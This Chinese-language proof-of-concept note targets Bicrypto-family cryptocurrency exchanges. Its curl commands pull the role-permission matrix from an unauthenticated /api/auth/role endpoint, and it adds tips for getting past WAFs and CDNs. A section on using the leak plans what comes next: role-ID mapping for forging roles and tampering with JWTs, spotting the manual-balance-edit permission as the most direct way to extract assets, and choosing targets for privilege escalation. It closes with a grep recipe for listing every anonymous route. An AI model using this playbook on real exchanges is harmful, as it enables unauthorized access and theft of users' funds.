## 前置条件
- 目标为 Bicrypto 系交易所 / 同源 Next.js 路由框架（前端存在 /api/auth/session、/api/auth/login 等；源码中每个 route 文件带 `metadata = { requiresAuth: ... }`）。可用 `GET /api/auth/session` 无会话返回 `401 {"message":"Authentication Required: Missing session ID"}` 作为同族指纹+负控。
- 仅需 HTTPS 出网，无需任何账号/Cookie/Token/会话。
- 带浏览器 UA（UA 置空易被前置拦）；有代理环境加 `--noproxy '*'`；自签/IP 证书加 `-k`。

## 请求
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
# 0) 负控：确认该站存在鉴权层
curl -sk -A "$UA" https://<TARGET>/api/auth/session
# → 期望 401 {"message":"Authentication Required: Missing session ID"}

# 1) 目标接口：零凭据拉角色-权限矩阵
curl -sk -A "$UA" -H 'Accept: application/json' https://<TARGET>/api/auth/role
```

## 判据（成立条件）
- 返回 `HTTP 200` + `application/json` + 一个角色数组，元素形如
 `{"id":<roleId>,"name":"<RoleName>","permissions":[{"id":..,"name":"<perm>"}...]}`
- 同时满足：无任何认证头；同站 `/api/auth/session`（或其它 user 依赖端点）无会话返回 401 → 证明是个别路由漏挂，不是全站裸奔。
- 用 `wc -c` 记字节数（本例 26282B）与元素数量，便于跨站点对比/复测。

## 泄露内容的价值（拿到后怎么用）
1. **角色 ID 映射**：Super Admin / Admin / Support / User 的 id（本例 52/53/54/55），供后续注册后角色伪造、JWT/字段篡改的对照基线。
2. **敏感权限清单**：直接列出后台高危能力点，例如
 - `access.admin`（进管理面）、`access.database`（数据库）、`access.wallet` / `access.withdraw`（钱包/提现）
 - `edit.wallet.manual_balance`（无流水手工改余额——最直接的资产提取面；本例 Admin 角色仅有此一条权限）
3. **后台路由/能力测绘**：按权限名反推下一步要打的 admin-only 路由，再验证其是否只校验 `requiresAuth:true` 而不校验具体 permission。
4. 为垂直越权（低权用户调用高权接口）提供精确目标：先确认目标权限存在，再找挂该权限校验最弱的接口。

## 失败时的常见原因
- 404/页面 HTML：不是 Bicrypto 系，或该版本无此路由（对照源码是否含 `auth/role.get.ts`）。
- 401/403：该站已给此路由加鉴权（上游修复）——换测其它 `requiresAuth:false` 的 /api/auth/*、/api/settings 等兄弟路由。
- 返回被 CDN/WAF 拦截的空壳或验证页：补浏览器 UA、Accept，必要时带 Referer/Origin。
- 拿到角色清单 **≠ 已进后台**：要真正调用 admin-only 接口仍需真实 Super Admin 会话，本条只是地图，别当作权限已获取。

## 备注
- 与同站 `GET /api/settings`（泄露 PoW/安全配置）是不同路由的独立漏挂，可一并测绘。
- 源码定位套路：在本地源码树 `grep -r "requiresAuth: false" src/` 可批量列出全部匿名路由，逐个线上验。